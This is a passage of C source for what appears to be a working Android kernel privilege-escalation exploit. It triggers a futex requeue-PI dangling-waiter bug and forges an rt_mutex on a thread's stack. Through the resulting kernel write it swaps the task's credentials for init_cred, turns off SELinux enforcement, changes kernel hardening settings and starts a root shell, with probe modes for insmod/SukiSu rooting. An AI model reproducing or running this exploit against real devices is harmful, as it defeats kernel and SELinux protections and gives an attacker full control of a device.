                     * this process is in the kernel domain, so /data/local/tmp
                     * is closed to it (avc: denied { search } shell_data_file).
                     * Switching domain would not help: /proc/<pid> was created
                     * while this process was still u:r:shell:s0, and it is that
                     * cached inode label the kernel domain cannot search.  In
                     * mode 52 the child - which is in the module's permissive
                     * domain - writes the completion mark after the script; for
                     * mode 51 run.ps1 reads /proc/modules instead. */
                    mark((st & 0xff) == 0 ? (g_probe == 52 ? "sukisu-done" : "insmod-done")
                                          : (g_probe == 52 ? "sukisu-failed" : "insmod-failed"));
                }
            }
        }
        /* Leave the way mode 28 did: exit normally.  Keeping the process alive
         * with three stage-W threads that still carry dangling pi_blocked_on
         * pointers was what preceded the last two spontaneous reboots.
         * stdout goes to gl12.out, and _exit() does not flush it. */
        fflush(stdout);
        mark("main-exit");
        _exit(0);
    }

    /* W comes up first and only reports its stack; the stage threads must not
     * start before the forged lock address is known, or they race ahead. */
    {
        static struct fset fs;
        g_fs = &fs;
        fs.L = fs.L2 = fs.M1 = fs.M2 = fs.Bf = 0;
    }
    pthread_create(&thW, NULL, w_thr, NULL);

    /* The forged rt_mutex has to live in memory that is certainly zero: an
     * empty waiter tree, owner == NULL and an unlocked wait_lock.  W's own vmap
     * stack gives us such a page once W has told us where its stack is. */
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (g_stack_base) {
        g_fake_lock = g_stack_base + 0x100;
        g_zero_val  = g_stack_base + 0x200;
        g_zero_tgt  = g_stack_base + 0x208;
        printf("[+] fake lock page: 0x%llx (W stack base 0x%llx)\n",
               (unsigned long long)g_fake_lock, (unsigned long long)g_stack_base);
    } else {
        printf("[!] no stack leak, falling back to init_stack page\n");
    }
    {
        uint64_t zlock = g_fake_lock ? g_fake_lock : (g_text + OFF_INIT_STACK + 0x1000);
        uint64_t zval  = g_zero_val  ? g_zero_val  : (g_text + OFF_INIT_STACK + 0x2000);
        uint64_t ztgt  = g_zero_tgt  ? g_zero_tgt  : (g_text + OFF_INIT_STACK + 0x2008);

        g_lock = zlock;                       /* always a dead zero page */
        switch (g_probe) {
        case 1:  g_pc = 0;                    g_right = g_text + OFF_SELINUX_STATE; break;
        case 2:  g_pc = g_text + OFF_INIT_CRED; g_right = ztgt;                   break;
        case 3:  g_pc = zval;                 g_right = g_cur + TASK_CRED;          break;
        case 4:  g_pc = g_text + OFF_INIT_CRED; g_right = g_task + TASK_CRED;         break;
        case 8:  g_pc = g_cur + TASK_CRED - 0x10; g_right = ztgt;                   break;
        case 9:  g_pc = 0;                    g_right = g_text + OFF_PERF_PARANOID; break;
        case 10: g_pc = g_text + OFF_RND_VA_SPACE - 8; g_right = ztgt;                 break;
        case 11: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_cur + TASK_CRED;    break;
        case 12: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_text + OFF_PERF_PARANOID; break;
        /* observed erase: stamp a parent so that the tie-break write lands on the
         * readable sysctl_perf_event_paranoid, keep the main write in a zero page */
        case 13: g_pc = g_text + OFF_PERF_PARANOID - 8; g_right = ztgt;               break;
        /* same page as cred but harmless field: tie-break write hits comm */
        case 16: g_pc = g_cur + TASK_CRED;             g_right = ztgt;               break;
        /* no-op cred write: the value written back is the credential the task
         * already has, so only the tie-break write (cred+8) changes anything */
        case 15: g_pc = g_my_cred;                     g_right = g_cur + TASK_CRED;  break;
        /* cred swap, but main stays in userspace afterwards: separates "the
         * new cred is broken" from "a syscall path is unhappy with it" */
        case 17: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* real_cred first: tells us whether the two cred pointers disagreeing
         * is what breaks, or the value itself */
        case 18: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + 0x7e0;     break;
        case 19: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 22: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 23: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 24: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 25: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 26: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* disable SELinux: main write *(selinux_state) = init_stack, whose low
         * 16 bits are 0 so bytes 0 (initialized) and 1 (enforcing) become 0. */
        case 27: g_pc = g_text + OFF_INIT_STACK;       g_right = g_text + OFF_SELINUX_STATE; break;
        case 28: g_pc = g_text + OFF_INIT_CRED;         g_right = g_cur + TASK_CRED;        break;
        default: g_pc = g_text + OFF_INIT_CRED; g_right = g_cur + TASK_CRED;        break;
        }
    }
    printf("[+] pc=0x%llx target=0x%llx fake_lock=0x%llx task=0x%llx\n",
           (unsigned long long)g_pc, (unsigned long long)g_right,
           (unsigned long long)g_lock, (unsigned long long)g_task);
    printf("[+] stamp offsets: pc=0x%x right=0x%x left=0x%x task=0x%x lock=0x%x prio=0x%x\n",
           STAMP_OFF(W_PC), STAMP_OFF(W_RIGHT), STAMP_OFF(W_LEFT),
           STAMP_OFF(W_TASK), STAMP_OFF(W_LOCK), STAMP_OFF(W_PRIO));

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);

    pthread_create(&thHB, NULL, hb_thr, NULL);

    waitv(&g_h_locked);
    waitv(&g_w_owns_bf);
    waitv(&g_w_owns_m2);

    g_t2_go = 1;
    __sync_synchronize();
    waitv(&g_t2_owns_m1);
    ms(120);

    g_t1_go = 1;
    __sync_synchronize();
    ms(150);
    g_h_unlock = 1;
    __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1);
    ms(250);
    printf("[+] stage1 ready: T1 owns L, T2 owns M1, W owns M2/Bf\n");

    mark("stage1-ready");

    g_w_queued = 1;
    __sync_synchronize();
    ms(250);
    printf("[dbg] L=%d(0x%x) M1=%d M2=%d Bf=%d tids T1=%d T2=%d W=%d\n",
           g_fs->L, (unsigned)g_fs->L, g_fs->M1, g_fs->M2, g_fs->Bf, g_tid_t1, g_tid_t2, g_tid_w);
    printf("[dbg] state T1=%c T2=%c W=%c  T1_done=%d T1_ret=%d  W_returned=%d W_ret=%d\n",
           state_of(g_tid_t1), state_of(g_tid_t2), state_of(g_tid_w),
           g_t1_done, g_t1_ret, g_w_returned, g_w_ret);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#1 = %d (%s)%s\n", r1, r1 ? strerror(-r1) : "ok",
           r1 == -EDEADLK ? "  <<< dangling waiter" : "");
    if (r1 != -EDEADLK) { ms(300); return 1; }

    g_fs->L = 0;
    __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#2 = %d (%s)\n", r2, r2 ? strerror(-r2) : "ok");
    if (!waitms(&g_w_returned, 3000)) { printf("[!] W did not return\n"); ms(1000); return 2; }
    printf("[+] W returned ret=%d, now spinning in userspace\n", g_w_ret);

    mark("stage2-requeue2");

    /* T2's timed wait must expire so that W has no pi waiters left */
    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) {
        printf("[!] T2 did not time out\n");
        return 2;
    }
    printf("[+] T2 left M2 wait, ret=%d (%s) -> W's pi_waiters empty\n",
           g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");

    mark("t2-gone");
    g_stamp_go = 1;
    __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] W did not stamp\n"); return 2; }
    printf("[+] W stamped waiter, setsockopt ret=%d\n", g_stamp_ret);
    mark("stamped");

    /* raise H_B's priority: allowed here, RLIMIT_NICE=40 */
    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, -10);
        printf("[+] setpriority(H_B,-10) = %d errno=%d\n", r, errno);
    }

    mark("pre-trigger");
    if (g_probe == 22 || g_probe == 23 || g_probe == 24) {
        pthread_t thP;
        prog_open();
        pthread_create(&thP, NULL, prog_thr, NULL);
        ms(120);
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        pthread_t thLOG;
        pthread_create(&thLOG, NULL, logger_thr, NULL);
        /* say it before the trigger: from here on main makes no syscall at all */
        printf("[+] main spinning, logger thread reports\n");
    }
    g_hb_go = 1;
    __sync_synchronize();
    if (g_probe == 22 || g_probe == 23 || g_probe == 24 || g_probe == 25 || g_probe == 26) {
        /* the last value visible to the watcher is the last syscall that made it */
        mark("L0");
        {
            /* userspace-only delay so the trigger has certainly completed */
            unsigned long d; volatile unsigned long k = 0;
            for (d = 0; d < 40000000UL; d++) k += d;
        }
        mark("L1");
        if (g_prog) g_prog[0] = 'S';
        if (g_probe == 22) {
            syscall(__NR_getpid);
            if (g_prog) g_prog[0] = 'p';
            syscall(__NR_getuid);
            if (g_prog) g_prog[0] = 'u';
            syscall(__NR_gettid);
            if (g_prog) g_prog[0] = 't';
            syscall(__NR_nanosleep, &(struct timespec){0, 1000000}, NULL);
            if (g_prog) g_prog[0] = 'n';
            syscall(__NR_write, 1, "W", 1);
            if (g_prog) g_prog[0] = 'w';
            {
                int fd = syscall(__NR_openat, AT_FDCWD, "/proc/self/status", O_RDONLY, 0);
                if (g_prog) g_prog[0] = 'o';
                if ((long)fd >= 0) syscall(__NR_close, fd);
            }
            if (g_prog) g_prog[0] = 'c';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 26) {
            /* We are uid 0 with full caps but in the kernel domain, so file
             * writes are denied by SELinux.  If the kernel domain may still
             * write selinuxfs, this flips the whole system to permissive and
             * makes every later step possible. */
            int fd = syscall(__NR_openat, AT_FDCWD, "/sys/fs/selinux/enforce", O_WRONLY, 0);
            if (fd >= 0) {
                syscall(__NR_write, fd, "0", 1);
                syscall(__NR_close, fd);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 25) {
            /* commit_creds() has BUG_ON(task->cred != real_cred): fork() gives
             * the child a fresh cred that is both real_cred and cred, copied
             * from the swapped one, so the child may exec without tripping it. */
            long pid;
            mark("L2");
            write(1, "[25] pre-fork\n", 14);
            pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; grep -E 'Uid|Gid|CapEff' /proc/self/status",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                mark("C1");
                write(1, "[25] child alive\n", 17);
                {
                    long e = syscall(__NR_execve, "/system/bin/sh", av, ep);
                    char cb[48];
                    snprintf(cb, sizeof(cb), "C2 exec=%ld errno=%d", e, errno);
                    mark(cb);
                }
                write(1, "[25] exec failed\n", 18);
            } else {
                char b[64];
                int n;
                snprintf(b, sizeof(b), "L3 pid=%ld errno=%d", pid, errno);
                mark(b);
                n = snprintf(b, sizeof(b), "[25] fork pid=%ld\n", pid);
                write(1, b, n);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 24) {
            /* commit_creds() also fixes real_cred and the gid garbage */
            syscall(__NR_setresgid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'g';
            syscall(__NR_setresuid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'U';
            {
                long r = syscall(__NR_setuid, 0);
                (void)r;
            }
            if (g_prog) g_prog[0] = 'V';
            {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                syscall(__NR_execve, "/system/bin/sh", av, ep);
            }
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else {
            static char *const av[] = { "sh", "-c",
                "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                NULL };
            static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
            syscall(__NR_execve, "/system/bin/sh", av, ep);
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        }
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        volatile unsigned long sink = 0;
        for (;;) { unsigned long i; for (i = 0; i < 1000000UL; i++) sink += i; }
    }
    if (g_probe == 7) {
        /* no syscall at all after the write: isolates "the cred value is
         * broken" from "some syscall path is unhappy with it" */
        volatile unsigned long sink = 0;
        char b[96];
        unsigned long i;
        for (i = 0; i < 4000000UL; i++) sink += i;
        snprintf(b, sizeof(b), "spin done euid=%d sink=%lu",
                 (int)geteuid(), (unsigned long)sink);
        mark(b);
        printf("[+] %s\n", b);
    } else {
        /* fine-grained survival marks: a panic before the check leaves the
         * last tick here, which tells us whether main or H_B died. */
        char b[96];
        int i;
        for (i = 0; i < 16; i++) {
            ms(10);
            if (g_probe == 0) { snprintf(b, sizeof(b), "t+%dms", (i + 1) * 10); mark(b); }
        }
    }
    if (!waitms(&g_hb_started, 1000)) printf("[!] H_B not started\n");
    {
        /* record the outcome before anything else can go wrong */
        char b[128];
        snprintf(b, sizeof(b), "post-trigger uid=%d euid=%d gid=%d hb_ret=%d hb_done=%d",
                 (int)getuid(), (int)geteuid(), (int)getgid(), g_hb_ret, g_hb_done);
        mark(b);
        printf("[+] %s\n", b);
    }

    if (g_probe == 1 || g_probe == 9 || g_probe == 10 || g_probe == 12 || g_probe == 13) {
        char b[64];
        char m[160];
        int fd;
        ssize_t rn = -1;
        if (g_probe == 1) {
            fd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[probe] selinux enforce = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "probe-enforce=%s", rn > 0 ? b : "?\n");
        } else if (g_probe == 10) {
            fd = open("/proc/sys/kernel/randomize_va_space", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[collat] randomize_va_space = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "collat-rndva=%s", rn > 0 ? b : "?\n");
        } else {
            fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[zero] perf_event_paranoid = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "zero-paranoid=%s", rn > 0 ? b : "?\n");
        }
        mark(m);
        ms(200);
        return 0;
    }

    mark("after-write");
    {
        /* probe modes do not touch cred: show the process name so that a
         * collateral write into task_struct+0x7f0 (comm) is visible */
        char nm[17];
        memset(nm, 0, sizeof(nm));
        if (syscall(__NR_prctl, 15 /*PR_GET_NAME*/, nm) == 0) {
            char hx[64];
            int k;
            char *o = hx;
            for (k = 0; k < 8; k++) o += sprintf(o, "%02x", (unsigned char)nm[k]);
            *o = 0;
            printf("[+] comm=%s hex=%s\n", nm, hx);
        }
    }
    show_ids("after write");
    if (geteuid() == 0 || getuid() == 0) {
        printf("[+] cred write landed, we are root\n");
        if (setresgid(0, 0, 0) < 0) printf("[!] setresgid: %s\n", strerror(errno));
        if (setresuid(0, 0, 0) < 0) printf("[!] setresuid: %s\n", strerror(errno));
        show_ids("after setresuid");
        fflush(stdout);
        execl("/system/bin/sh", "sh", (char *)0);
        perror("execl sh");
        return 0;
    }
    printf("[-] no root, cred was not replaced\n");
    ms(200);
    return 3;
}
